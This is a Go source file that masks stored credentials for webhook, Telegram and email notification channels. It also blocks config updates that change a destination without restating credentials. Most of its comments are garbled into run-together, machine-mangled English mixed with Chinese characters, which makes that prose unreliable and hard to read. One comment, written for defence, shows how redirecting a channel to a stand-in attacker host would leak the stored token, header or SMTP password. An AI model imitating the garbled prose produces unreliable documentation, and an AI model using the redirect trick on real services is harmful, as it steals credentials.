package notify

import (
	"encoding/json"
	"fmt"
	"strings"
)

// MaskedPrefix iscovercodevalueofmarkfrontsuffix。API backshowcredentialwhenusecarrythisfrontsuffixofvaluereplaceswitchrealcontent，
// updateinterfacereceivetocarrythisfrontsuffixofvaluei.e.understandis「maintainlibraryinoriginalvaluenotchange」。
//
// usefrontsuffixandnotisemptystringorcertainsolidsetusuallyvolume，isis了cansmoothcarrycarryaboveonepointcan辨识information
// （see MaskedValue），letuserareadividegetoutput「thisiswhichcountmachinedeviceperson」andnotmustheavynew粘贴key。
const MaskedPrefix = "__masked__"

// MaskedValue generateonecountcovercodevalue：
//
//	"__masked__"              originalvalue太短，nottoanyprompt
//	"__masked__:…ab12cd"      carryaboveoriginalvalue末 6 bitdois辨识prompt
//
// only暴露末 6 bitis刻meaningselectof：Webhook addressof辨识informationin末segment（such asenterprise微信of key、
// Feishuofmachinedeviceperson id），andfrontsuffixsomeeachmachinedevicepersoneach othersame、no辨识pricevalue。末 6 bitnotsufficientby
// restorecredential，butsufficientbyletconfigurationonerecognizeoutput「is我thatcount群」。
func MaskedValue(secret string) string {
	if len(secret) <= 6 {
		return MaskedPrefix
	}
	return MaskedPrefix + ":…" + secret[len(secret)-6:]
}

// IsMasked reportcertainvalueiselseiscovercodevalue（i.e.interfacebackshowafternotbymodify）。
func IsMasked(v string) bool { return strings.HasPrefix(v, MaskedPrefix) }

// MaskConfig returnconfigurationof副this，tothischannelofcredentialfieldreplaceswitchbecomecovercodevalue。
//
// unknownchanneltypereturnempty map andnotisoriginalconfiguration——宁canlet UI show「configurationnotcanuse」，
// alsonotneedinchanneltypeunable toidentifywhentocancancontaincredentialoforiginalcontentwholecount吐backgo。
// noncredentialfieldas iskeep，UI justcancorrectusuallyshow。
func MaskConfig(kind string, cfg map[string]any) map[string]any {
	channel, ok := Get(kind)
	if !ok {
		return map[string]any{}
	}
	secrets := map[string]bool{}
	for _, k := range channel.SecretKeys() {
		secrets[k] = true
	}
	out := make(map[string]any, len(cfg))
	for k, v := range cfg {
		if !secrets[k] {
			out[k] = v
			continue
		}
		// headers thisclassneststructureoverallbyonecountcredentialprocess：one by onecountsubkeyjudgmentneedneedeachchannel
		// againdeclarationoneset「whichsomesubkeyiscredential」ofrulethen，complexdegree远exceedreceive益。
		if s, ok := v.(string); ok {
			out[k] = MaskedValue(s)
			continue
		}
		out[k] = MaskedPrefix
	}
	return out
}

// ErrDestinationChangedWithoutCredentials tableshow「targetaddresschange了，butcallwaynofor
// credentialfieldtablestate」。returnitandnotis默默putrowor默默discardcredential，managebysee PrepareConfigUpdate。
type ErrDestinationChangedWithoutCredentials struct {
	Changed []string // happenchangeofeyeofgroundkey
	Missing []string // notexplicittablestateofcredentialkey
}

func (e *ErrDestinationChangedWithoutCredentials) Error() string {
	return "targetaddress（" + strings.Join(e.Changed, "、") + "）alreadychange，pleasesamewhenheavynewfillwritecredentialfield（" +
		strings.Join(e.Missing, "、") + "）：fillenternewvalue，orexplicitkeepemptytableshownotagainneedneedcredential。" +
		"originalcredentialonlyforoldaddressvalid，continue沿useetcattoitexchangetonewaddress。"
}

// PrepareConfigUpdate mergeandchannelconfiguration，andprocess「targetaddresschange」thisonesafefullsensitive情况。
//
// itreplacenakedof MergeConfig useinchannelupdatepathabove，resolveofisthissampleoneitemrealtestcanrowofpath：
// targetaddress（messagesend往which）andcredential（usewhatidentitysend）istwosetstandalonefield，and MergeConfig
// for「notmentionandofkey」onelawkeeplibraryinoriginalvalue。atisanycan PATCH channelofpersononlyneed**onlychangeaddress、
// forcredentialavoidandnot谈**，thencanletservicedevicetolibraryhereoftruecredentialsendtoselfselfcontrolofendpoint：
//
//	webhook  {config:{url:"https://attacker.tld"}}  → original Authorization headrandomrequestoutsidesend
//	telegram {config:{base_url:"https://attacker.tld"}} → /bot<trueToken>/sendMessage
//	email    {config:{host:"smtp.attacker.tld"}}    → STARTTLS afterexchangeoutputusernameandpassword
//
// thisitempathcompletefullsilent、notdependencyheavytargeted（sorejectcrosshostskipconvert挡not住it），
// andanddirect击穿了thispackagecovercodemechanismoftarget——「credentialnotbackshowtobrowsedevice」。
//
// rulethen：onlyneedcertaineyeofgroundkeybychangebecomenewvalue，callwaythenmustfor**eachonecount**credentialkeyexplicittablestate：
//   - tooutputnewvalue → usenewvalue
//   - explicitpassemptystring → thisfieldnotagainneedneedcredential（keepclearsemantic）
//   - as isbackpasscovercodevalue / 干脆notmentionthiscountkey → reject
//
// ththreetypeofsoalsoreject，isbecauseis「covercodevalue」ofcontainmeaningcorrectis「沿useoldcredential」，andoldcredential
// onlyforoldaddressvalid。thishere刻meaningnotdo「automaticdiscardcredential」——thatforoptionalcredentialfield
// （webhook of headers、email of password）sessionsilentchangebecome「鉴权not了butinterfacereturn 200」，
// compareerrormore难arrangecheck。宁canletoperationonemultiplefillonesecondary。
func PrepareConfigUpdate(kind string, stored, incoming map[string]any) (map[string]any, error) {
	channel, ok := Get(kind)
	if !ok {
		return nil, fmt.Errorf("channeltype %q notregister", kind)
	}
	secrets := channel.SecretKeys()
	destinations := channel.DestinationKeys()

	// noncharacterstringofcredentialvalue（such as webhook of headers iscountforimage）hereifembed着covercodecharacterfacevolume，
	// instructioncallwayto「maintainoriginalvalue」ofsentinel塞enter了structurebodyinsidedepartment。MergeConfig onlyrecognize「characterstring
	// andcarryfrontsuffix」iscovercode，thistypeshapestatesessionbywhengeneralpassforimageas isexistbelowgo——libraryheretrueoffallbelowcharacterfacevolume
	// "__masked__"，aftercontinue鉴权silentinvalidandnoanyerror。宁can拒drop。
	//
	// thiscountcheckmustputin**mostfrontface**：addressnotchangewhensessiongomentionfrontreturn，putinafterfacethenetcat
	// onlycoverage了「changeaddress」thisoneitempath（firstversionthenisthis么putwrongof，testdirectcatchto了）。
	if err := rejectMaskedInContainers(incoming, secrets); err != nil {
		return nil, err
	}

	// findoutputtruecorrectbychangedropofeyeofgroundkey。covercodevalueetcat「notchange」。
	var changed []string
	for _, key := range destinations {
		raw, present := incoming[key]
		if !present {
			continue
		}
		s, isStr := raw.(string)
		if isStr && IsMasked(s) {
			continue
		}
		if !sameConfigValue(raw, stored[key]) {
			changed = append(changed, key)
		}
	}
	if len(changed) == 0 {
		// addressnotchange，gogeneralpassmergeand（covercodevaluekeeporiginalvalue、emptystringclear、thatremainingcoverage）。
		return MergeConfig(stored, incoming), nil
	}

	// addresschange了：requireforeachcredentialkeyexplicittablestate。
	var missing []string
	for _, key := range secrets {
		raw, present := incoming[key]
		if !present {
			missing = append(missing, key)
			continue
		}
		if s, isStr := raw.(string); isStr && IsMasked(s) {
			missing = append(missing, key)
		}
	}
	if len(missing) > 0 {
		return nil, &ErrDestinationChangedWithoutCredentials{Changed: changed, Missing: missing}
	}
	return MergeConfig(stored, incoming), nil
}

// rejectMaskedInContainers rejecttocovercodesentinelembedinnoncharacterstringstructureheresubmit。
//
// covercodemechanismoffrontmentionis「wholecountvaluetheniscountcharacterstring」。像 webhook of headers thistypeforimagefield，
// onlycanoverallcovercode（writebecomecharacterstring "__masked__"）oroverallsubmit；tosentinel塞enterforimageinsidedepartment
// sincetablereachcannot「maintainnotchange」，又sessionbywhenbecomerealvalueexistenterlibrary。
func rejectMaskedInContainers(incoming map[string]any, secretKeys []string) error {
	for _, key := range secretKeys {
		raw, present := incoming[key]
		if !present {
			continue
		}
		if _, isStr := raw.(string); isStr {
			continue
		}
		encoded, err := json.Marshal(raw)
		if err != nil {
			continue
		}
		if strings.Contains(string(encoded), MaskedPrefix) {
			return fmt.Errorf("field %s ofcontentherecontaincovercodemark %q：thisfieldonlycanoverallkeepemptytableshow沿use、oroverallsubmitnewvalue，cannotinstructurebodyinsidedepartment夹carrycovercodeoccupybit",
				key, MaskedPrefix)
		}
	}
	return nil
}

// sameConfigValue comparetwocountconfigurationvalueiselseetcprice。use JSON sequencecolumntransformcompareisis了smoothcarryprocess
// type差异——frontendsubmitofportis number，andlibraryherereadbackcomeofis float64，direct == sessionmistakejudge。
//
// 「empty」mustfirstreturnonetransformagaincompare：emptystringand「keynot existin」inthiscountconfigurationmodelhereissameonecountstatus，
// becauseis MergeConfig toemptystringwhenexplicitclear、direct delete dropthiskey。notreturnonetransformofword，onecount
// 始终keepemptyofoptionaleyeofgroundfield（Telegram of base_url isonlyonethissampleoffield：keepemptyi.e.use
// officialwayaddress）sessiongobecomethisitempath——
//
//	createwhenexistbelow base_url:""  →  firstsecondarysaveby MergeConfig deletekey
//	→ secondsecondarysavewhen incoming is ""、stored lackkey，byjudgebecome「addresschange了」
//	→ credentialiscovercodevalue → 400「targetaddressalreadychange，pleasesamewhenheavynewfillwritecredentialfield」
//
// thisaftereachsecondarysaveallfailed，除nonuserheavynew粘贴one遍 Bot Token，and他whatallnotchange。
func sameConfigValue(a, b any) bool {
	if isBlankConfigValue(a) && isBlankConfigValue(b) {
		return true
	}
	ra, errA := json.Marshal(a)
	rb, errB := json.Marshal(b)
	if errA != nil || errB != nil {
		return false
	}
	return string(ra) == string(rb)
}

// isBlankConfigValue determineonecountconfigurationvalueiselseis「empty」。
// port径mustand MergeConfig ofcleardetermineonecause（strings.TrimSpace(s) == ""），
// elsethensessionappear「MergeConfig recognizeisthisdelete、sameConfigValue recognizeishavevalue」of夹缝。
func isBlankConfigValue(v any) bool {
	if v == nil {
		return true
	}
	s, ok := v.(string)
	return ok && strings.TrimSpace(s) == ""
}

// MergeConfig to incoming mergeandto stored ofabove，useatupdatechannelconfiguration。
//
// rulethen：
//   - incoming herevalueiscovercodeofkey → keep stored oforiginalvalue（usernotchangethiscountfield）
//   - incoming herevalueisemptystringofkey → viewisexplicitclear，deletethiskey
//   - thatremainingkey → use incoming ofvaluecoverage
//   - stored herehaveand incoming herenoofkey → keep（scopedepartmentupdatesemantic）
//
// emptystringiselsecalculate「clear」needneedclarify：frontendtablesingletonotfilloffieldsubmitisemptystring，
// iftoitwhenbecomevalidvaluewriteenter，sessionto「keepemptybykeeporiginalvalue」offieldtrueofcleardrop。
// thishereselectexplicitclear，becauseisneedclearonecountsetwrongoffieldwhen，usernodo notoftablereachway
// （拖gofieldcanareadivide「notmentionsupply」and「mentionsupplyemptyvalue」，but UI usenottothiscountareado not）。
func MergeConfig(stored, incoming map[string]any) map[string]any {
	out := make(map[string]any, len(stored)+len(incoming))
	for k, v := range stored {
		out[k] = v
	}
	for k, v := range incoming {
		if s, ok := v.(string); ok {
			if IsMasked(s) {
				continue // covercodevalue = notmodify，keep stored
			}
			if strings.TrimSpace(s) == "" {
				delete(out, k)
				continue
			}
			out[k] = s
			continue
		}
		out[k] = v
	}
	return out
}
